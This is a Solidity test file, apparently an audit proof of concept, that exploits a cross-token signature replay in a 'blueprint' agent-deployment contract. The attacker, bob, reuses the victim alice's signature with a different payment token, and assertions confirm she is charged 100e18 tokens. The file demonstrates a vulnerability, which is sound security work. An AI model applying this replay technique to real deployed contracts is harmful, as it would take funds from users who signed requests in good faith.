// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_112_L04_r2 is ExhibitHarness {
    address alice;
    address bob;
    MockERC20 tokenA;
    bytes32 projL04;
    bytes32 reqL04;

    string constant PROPOSAL = "proposal";
    string constant SERVER = "app.crestal.network";
    string constant CONFIG = "config-v1";
    string constant PROOF = "proof-v1";
    address constant FEE_WALLET = 0x7D8be0Dd8915E3511fFDDABDD631812be824f578;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        tokenA = new MockERC20();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _measureToken(address(tokenA));

        _setupProtocol();
        _setupAlice();
        _createAndProve();
        _attack();
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(tokenA));
        blueprint.addPaymentAddress(address(mockToken));

        blueprint.setCreateAgentTokenCost(address(tokenA), 0);
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        blueprint.setUpdateCreateAgentTokenCost(address(tokenA), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupAlice() private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAndProve() private {
        projL04 = keccak256("project-l04");

        vm.prank(alice);
        reqL04 = blueprint.createAgentWithToken(
            projL04, PROPOSAL, workerAddress, SERVER, address(tokenA)
        );

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projL04, reqL04, PROOF);
    }

    function _attack() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projL04, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projL04, reqL04, CONFIG, sig
        );

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, 100e18, "cross-token replay did not charge victim");
        assertEq(mockToken.balanceOf(FEE_WALLET), 100e18, "fee wallet did not receive payment");
    }
}
